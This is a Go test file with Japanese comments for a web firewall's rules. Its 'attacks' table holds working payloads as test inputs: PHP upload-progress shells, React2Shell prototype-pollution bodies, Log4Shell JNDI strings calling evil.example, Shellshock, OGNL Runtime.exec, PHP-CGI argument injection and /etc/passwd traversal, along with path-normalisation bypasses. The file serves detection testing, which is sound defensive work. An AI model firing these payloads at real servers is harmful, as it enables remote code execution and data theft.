package rules

import (
	"net"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

type tc struct {
	name    string
	method  string
	target  string // そのまま届く URI（パス＋クエリ）
	headers map[string]string
	body    string
	want    string // 当たるべきワクチンの id（"" は何にも当たらない）
	chunked bool   // Content-Length 無し（chunked）で送る
	length  int64  // Content-Length を偽る（大きな本文の代わり）
}

func run(t *testing.T, s *Set, c tc) Result {
	t.Helper()
	m := c.method
	if m == "" {
		m = "GET"
	}
	r := httptest.NewRequest(m, c.target, strings.NewReader(c.body))
	for k, v := range c.headers {
		r.Header.Set(k, v)
	}
	if c.chunked {
		r.TransferEncoding = []string{"chunked"}
		r.ContentLength = -1
	}
	if c.length > 0 {
		r.ContentLength = c.length
	}
	var body []byte
	if c.body != "" {
		body = []byte(c.body)
	}
	return s.Check(&Req{R: r, IP: net.ParseIP("203.0.113.1"), Host: "example.com", Body: body})
}

func ids(res Result) string {
	var out []string
	for _, h := range res.Hits {
		out = append(out, h.ID)
	}
	return strings.Join(out, ",")
}

const mp = "multipart/form-data; boundary=XyZ"

// 実際に出回っている攻撃の形。
var attacks = []tc{
	{name: "php2shell 本文", method: "POST", target: "/index.php", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\n<?php system('id');?>\r\n--XyZ--", want: "php2shell-2026"},
	{name: "php2shell 大文字小文字・引用符なし", method: "POST", target: "/", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=php_session_upload_progress\r\n\r\nx\r\n--XyZ--", want: "php2shell-2026"},
	{name: "php2shell 数百のフィールド", method: "POST", target: "/index.php", headers: map[string]string{"Content-Type": mp},
		body: strings.Repeat("--XyZ\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nx\r\n", 600) + "--XyZ--", want: "php2shell-2026"},
	{name: "php2shell chunked のマルチパート", method: "POST", target: "/index.php", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ--", chunked: true, want: "php2shell-2026"},
	{name: "php2shell ファイル名に PHP", method: "POST", target: "/index.php", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"<?php system($_GET[1]);?>\"\r\n\r\nx\r\n--XyZ--", want: "php2shell-2026"},
	{name: "php2shell ファイル名にシリアライズ", method: "POST", target: "/index.php", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a|O:8:\"stdClass\":0:{}\"\r\n\r\nx\r\n--XyZ--", want: "php2shell-2026"},
	{name: "WP 更新フォルダ", target: "/wp-content/upgrade/wordpress-7.1.4-xyz/wordpress/wp-admin/setup-config.php?step=2", want: "wp-upgrade-setup-config-2026"},
	{name: "WP setup-config", method: "POST", target: "/wp-admin/setup-config.php?step=2", want: "wp-upgrade-setup-config-2026"},
	{name: "React2Shell", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": mp},
		body: `--XyZ` + "\r\n" + `Content-Disposition: form-data; name="0"` + "\r\n\r\n" + `{"then":"$1:__proto__:then","status":"resolved_model"}`, want: "react2shell-2025"},
	{name: "React2Shell __proto__ なし", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"status\":\"resolved_model\",\"value\":\"{}\"}\r\n--XyZ--", want: "react2shell-2025"},
	{name: "React2Shell rsc-action-id", method: "POST", target: "/", headers: map[string]string{"Rsc-Action-Id": "x", "Content-Type": mp},
		body: `{"_response":{"_prefix":"x"}}`, want: "react2shell-2025"},
	{name: "React2Shell 詰め物の後ろ", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": mp},
		body: strings.Repeat("A", 300<<10) + `"$1:constructor:constructor"`, want: "react2shell-2025"},
	{name: "React2Shell charset で逃げる", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"0\"\r\nContent-Type: text/plain; charset=utf-16le\r\n\r\nxx\r\n--XyZ--", want: "react2shell-2025"},
	{name: "React2Shell \\u00 エスケープ", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": "text/plain"},
		body: `{"\u005f\u005fproto\u005f\u005f":1}`, want: "react2shell-2025"},
	{name: "React2Shell URL エンコード", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": "application/x-www-form-urlencoded"},
		body: "0=%7B%22then%22%3A%22%241%3A%5F%5Fproto%5F%5F%3Athen%22%7D", want: "react2shell-2025"},
	{name: "React2Shell 大きすぎる送信", method: "POST", target: "/", headers: map[string]string{"Next-Action": "x", "Content-Type": mp},
		length: 5 << 20, want: "react2shell-2025-oversize"},
	{name: "Next.js middleware", target: "/dashboard", headers: map[string]string{"X-Middleware-Subrequest": "middleware:middleware:middleware"}, want: "nextjs-middleware-bypass-2025"},
	{name: "PHP-CGI %AD", method: "POST", target: "/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", want: "php-cgi-argument-2024"},
	{name: "PHP-CGI -d", target: "/index.php?-d+allow_url_include%3d1", want: "php-cgi-argument-2024"},
	{name: "Log4Shell UA", target: "/", headers: map[string]string{"User-Agent": "${jndi:ldap://evil.example/a}"}, want: "log4shell-2021"},
	{name: "Log4Shell 難読化", target: "/", headers: map[string]string{"X-Api-Version": "${${::-j}${::-n}di:rmi://x/y}"}, want: "log4shell-2021"},
	{name: "Log4Shell URL", target: "/?q=%24%7Bjndi:ldap://x/a%7D", want: "log4shell-2021"},
	{name: "Spring4Shell", method: "POST", target: "/app", headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
		body: "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", want: "spring4shell-2022"},
	{name: "OGNL", target: "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/", want: "ognl-injection-2022"},
	{name: "Struts Content-Type", method: "POST", target: "/x.action", headers: map[string]string{"Content-Type": "%{(#_='multipart/form-data').(@java.lang.Runtime@getRuntime())}"}, want: "ognl-injection-2022"},
	{name: "Apache パス", target: "/cgi-bin/.%2e/.%2e/.%2e/etc/passwd", want: "apache-path-traversal-2021"},
	// 「.%%32%65」のような壊れたエンコードは、Go の HTTP サーバーが 400 で弾くので届かない。
	{name: "Apache %2e%2e", target: "/icons/%2e%2e/%2e%2e/etc/passwd", want: "apache-path-traversal-2021"},
	{name: "Ignition", method: "POST", target: "/_ignition/execute-solution", want: "laravel-ignition-2021"},
	{name: "ThinkPHP", target: `/index.php?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=md5`, want: "thinkphp-rce-2018"},
	{name: "PHPUnit", method: "POST", target: "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", want: "phpunit-eval-stdin-2017"},
	{name: "Shellshock", target: "/cgi-bin/status", headers: map[string]string{"User-Agent": "() { :; }; /bin/bash -c 'id'"}, want: "shellshock-2014"},
	{name: "xmlrpc multicall", method: "POST", target: "/xmlrpc.php", headers: map[string]string{"Content-Type": "text/xml"},
		body: "<?xml version=\"1.0\"?><methodCall><methodName>system.multicall</methodName></methodCall>", want: "wp-xmlrpc-multicall"},
}

// 普通の利用。何にも当たってはいけない（誤検知の確認）。
var benign = []tc{
	{name: "トップ", target: "/"},
	{name: "日本語のパス", target: "/blog/%E3%81%8A%E7%9F%A5%E3%82%89%E3%81%9B"},
	{name: "検索", target: "/?s=%E9%85%8D%E7%B7%9A+-%E5%AE%89%E3%81%84"},
	{name: "クエリが - で始まる値", target: "/search?q=-d"},
	{name: "class という語", target: "/lessons?class=math&module=2"},
	{name: "WP 画像", target: "/wp-content/uploads/2026/10/photo.jpg"},
	{name: "WP 管理画面", target: "/wp-admin/post.php?post=12&action=edit"},
	{name: "WP 更新の一時フォルダの画像", target: "/wp-content/upgrade/readme.txt"},
	{name: "普通のファイル送信", method: "POST", target: "/upload", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a.pdf\"\r\n\r\n%PDF-1.7\r\n--XyZ--"},
	{name: "php2shell 普通のフォーム 50 項目", method: "POST", target: "/form.php", headers: map[string]string{"Content-Type": mp},
		body: strings.Repeat("--XyZ\r\nContent-Disposition: form-data; name=\"item[]\"\r\n\r\nx\r\n", 50) + "--XyZ--"},
	{name: "日本語のファイル名", method: "POST", target: "/upload.php", headers: map[string]string{"Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"見積書（2026年12月）.pdf\"\r\nContent-Type: application/pdf\r\n\r\n%PDF\r\n--XyZ--"},
	{name: "Next.js のフォームの Server Action", method: "POST", target: "/contact", headers: map[string]string{"Next-Action": "7f3a9c", "Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"1_$ACTION_ID_7f3a9c\"\r\n\r\n\r\n--XyZ\r\nContent-Disposition: form-data; name=\"1_name\"\r\n\r\n山田\r\n--XyZ\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n[\"$K1\"]\r\n--XyZ--"},
	{name: "Next.js の Server Action でファイル送信 600KB", method: "POST", target: "/upload", headers: map[string]string{"Next-Action": "7f3a9c", "Content-Type": mp},
		body: "--XyZ\r\nContent-Disposition: form-data; name=\"1_file\"; filename=\"photo.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n" + strings.Repeat("\xff\xd8B", 200<<10) + "\r\n--XyZ--"},
	{name: "Next.js の普通の Server Action", method: "POST", target: "/contact", headers: map[string]string{"Next-Action": "7f3a", "Content-Type": "text/plain"},
		body: `[{"name":"山田","message":"見積をお願いします"}]`},
	{name: "JSON の送信", method: "POST", target: "/api/items", headers: map[string]string{"Content-Type": "application/json"},
		body: `{"title":"テンプレート ${name} の説明","price":1200}`},
	{name: "xmlrpc の普通の呼び出し", method: "POST", target: "/xmlrpc.php", headers: map[string]string{"Content-Type": "text/xml"},
		body: "<methodCall><methodName>wp.getPosts</methodName></methodCall>"},
	{name: "普通のブラウザ", target: "/about", headers: map[string]string{"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
		"Accept": "text/html", "Cookie": "session=abc; theme=dark"}},
	{name: "波かっこを含むクエリ", target: "/search?q=%7Bfoo%7D"},
	{name: "Laravel の普通の画面", target: "/ignition-guide"},
}

func builtinSet(t *testing.T) *Set {
	s, err := New(nil, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	return s
}

func TestVaccinesCatchAttacks(t *testing.T) {
	s := builtinSet(t)
	for _, c := range attacks {
		res := run(t, s, c)
		if !res.Block || res.Hits[0].ID != c.want {
			t.Errorf("%s: %s に当たるはず（当たったもの: %q）", c.name, c.want, ids(res))
		}
	}
}

func TestVaccinesLeaveNormalRequestsAlone(t *testing.T) {
	s := builtinSet(t)
	for _, c := range benign {
		if res := run(t, s, c); len(res.Hits) > 0 {
			t.Errorf("%s: 誤検知（%s）", c.name, ids(res))
		}
	}
}

func TestEveryBuiltinVaccineHasAnAttackSample(t *testing.T) {
	covered := map[string]bool{}
	for _, c := range attacks {
		covered[c.want] = true
	}
	for _, v := range builtinSet(t).Vaccines() {
		if !covered[v.ID] {
			t.Errorf("ワクチン %s に攻撃の見本（試験）がありません", v.ID)
		}
	}
}

func TestOverridesAndUserRules(t *testing.T) {
	var user []*Rule
	err := yaml.Unmarshal([]byte(`
- id: admin-internal
  name: 管理画面は社内だけ
  path_prefix: /admin
  not_cidrs: [100.64.0.0/10]
  action: block
- id: stripe-webhook
  name: 決済の通知は通す
  path: /stripe/webhook
  action: allow
- id: attack-ua-1203
  name: 12/3 の攻撃と同じ表記でログイン
  methods: [post]
  path: /admins/login
  ua_regex: 'Chrome/130\.0\.0\.0'
  action: block
- id: watch-export
  name: 書き出しは記録だけ
  path_prefix: /export
  action: observe
`), &user)
	if err != nil {
		t.Fatal(err)
	}
	s, err := New(user, map[string]string{"php2shell-2026": "off", "log4shell-2021": "observe"}, "")
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		c     tc
		block bool
		allow bool
		hit   string
	}{
		{tc{target: "/admin/users"}, true, false, "admin-internal"},
		{tc{method: "POST", target: "/stripe/webhook", headers: map[string]string{"User-Agent": "${jndi:x}"}}, false, true, "stripe-webhook"},
		{tc{method: "POST", target: "/admins/login", headers: map[string]string{"User-Agent": "Mozilla/5.0 (Windows NT 10.0) Chrome/130.0.0.0 Safari/537.36"}}, true, false, "attack-ua-1203"},
		{tc{target: "/export/all.csv"}, false, false, "watch-export"},
		{tc{method: "POST", target: "/upload.php", headers: map[string]string{"Content-Type": mp}, body: "--XyZ\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n--XyZ--"}, false, false, ""}, // off にした
		{tc{target: "/", headers: map[string]string{"User-Agent": "${jndi:x}"}}, false, false, "log4shell-2021"},                                                                                                                 // 見るだけ
	}
	for _, x := range cases {
		res := run(t, s, x.c)
		got := ""
		if len(res.Hits) > 0 {
			got = res.Hits[0].ID
		}
		if res.Block != x.block || res.Allow != x.allow || got != x.hit {
			t.Errorf("%s: block=%v allow=%v hit=%q（期待 %v %v %q）", x.c.target, res.Block, res.Allow, got, x.block, x.allow, x.hit)
		}
	}
	// 社内（Tailscale）からの管理画面は止めない
	r := httptest.NewRequest("GET", "/admin/users", nil)
	if res := s.Check(&Req{R: r, IP: net.ParseIP("100.100.1.2"), Host: "example.com"}); res.Block {
		t.Error("社内からの管理画面は通すはず")
	}
}

func TestVaccineDirAddsAndReplaces(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "new.yaml"), []byte(`
id: newcms-2026
name: 架空の CMS の穴
cve: [CVE-2026-0001]
published: "2026-12-06"
path_regex: '(?i)/newcms/debug\.php'
---
id: wp-xmlrpc-multicall
name: xmlrpc は全部止める（差し替え）
path_regex: '(?i)/xmlrpc\.php$'
`), 0o644)
	s, err := New(nil, nil, dir)
	if err != nil {
		t.Fatal(err)
	}
	if res := run(t, s, tc{target: "/newcms/debug.php"}); !res.Block {
		t.Error("追加したワクチンが効いていない")
	}
	if res := run(t, s, tc{target: "/xmlrpc.php"}); !res.Block {
		t.Error("同じ id のワクチンは追加したものに差し替わるはず")
	}
	if s.Vaccines()[0].ID != "newcms-2026" {
		t.Error("一覧は公表日の新しい順")
	}
}

func TestBadConfigIsRejected(t *testing.T) {
	if _, err := New(nil, map[string]string{"no-such": "off"}, ""); err == nil {
		t.Error("無いワクチンの id は誤りにする")
	}
	if _, err := New([]*Rule{{Name: "空", Action: Block}}, nil, ""); err == nil {
		t.Error("条件の無い決まりは誤りにする")
	}
	if _, err := New([]*Rule{{Name: "式", Action: Block, Cond: Cond{PathRegex: "("}}}, nil, ""); err == nil {
		t.Error("壊れた正規表現は誤りにする")
	}
}

// // ・/./・;〜 と書いて「止める」決まりから外れたり、/../ で「通す」決まりに当たったりしない。
func TestRulesMatchOnCleanedPath(t *testing.T) {
	var user []*Rule
	if err := yaml.Unmarshal([]byte(`
- id: admin-internal
  name: 管理画面は社内だけ
  path_prefix: /admin
  not_cidrs: [100.64.0.0/10]
  action: block
- id: static-allow
  name: 静的ファイルは通す
  path_prefix: /static
  action: allow
- id: webhook
  name: 決済の通知は通す
  path: /stripe/webhook
  action: allow
`), &user); err != nil {
		t.Fatal(err)
	}
	s, err := New(user, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	for _, target := range []string{"//admin/", "/./admin/users", "/admin//users", "/x/../admin/", "/admin;a=1/users", "/static/../admin/users", "/static/..;/admin/users"} {
		r := httptest.NewRequest("GET", "http://example.com/", nil)
		r.URL.Path = target // httptest は // で始まるパスをホストと読むので、直接入れる
		res := s.Check(&Req{R: r, IP: net.ParseIP("203.0.113.9"), Host: "example.com"})
		if !res.Block || res.Allow {
			t.Errorf("%s: 管理画面の決まりで止めるはず（block=%v allow=%v）", target, res.Block, res.Allow)
		}
	}
	for _, target := range []string{"/static/app.css", "/static//app.css", "/stripe/./webhook"} {
		r := httptest.NewRequest("GET", "http://example.com/", nil)
		r.URL.Path = target
		if res := s.Check(&Req{R: r, IP: net.ParseIP("203.0.113.9"), Host: "example.com"}); !res.Allow {
			t.Errorf("%s: 通す決まりに当たるはず", target)
		}
	}
	// ワクチンの path_regex は、形をそろえた後でも当たる
	r := httptest.NewRequest("POST", "http://example.com/", nil)
	r.URL.Path = "//_ignition//execute-solution"
	if res := s.Check(&Req{R: r, IP: net.ParseIP("203.0.113.9"), Host: "example.com"}); !res.Block {
		t.Errorf("//_ignition//execute-solution: ワクチンで止めるはず: %+v", res.Hits)
	}
}

// 「通す」決まりの path_regex は、形をそろえたパスだけで比べる（/../ を挟んで通す決まりに当てられない）。
// 「止める」決まり・ワクチンの path_regex は、届いたままの形でも当たる（今までどおり）。
func TestAllowRegexMatchesOnlyCleanedPath(t *testing.T) {
	var user []*Rule
	if err := yaml.Unmarshal([]byte(`
- id: static-allow
  name: 静的ファイルは通す
  path_regex: '^/static/'
  action: allow
- id: raw-block
  name: 届いたままの形で止める
  path_regex: '/\.\./'
  action: block
`), &user); err != nil {
		t.Fatal(err)
	}
	s, err := New(user, nil, "")
	if err != nil {
		t.Fatal(err)
	}
	check := func(p string) Result {
		r := httptest.NewRequest("GET", "http://example.com/", nil)
		r.URL.Path = p
		return s.Check(&Req{R: r, IP: net.ParseIP("203.0.113.9"), Host: "example.com"})
	}
	if res := check("/static/app.css"); !res.Allow {
		t.Error("/static/app.css は通す決まりに当たるはず")
	}
	if res := check("/static/../admin/users"); res.Allow {
		t.Error("/static/../admin/users は通す決まりに当たってはいけない")
	}
	if res := check("/x/../admin/users"); !res.Block {
		t.Error("止める決まりの path_regex は、届いたままの形でも当たるはず")
	}
}
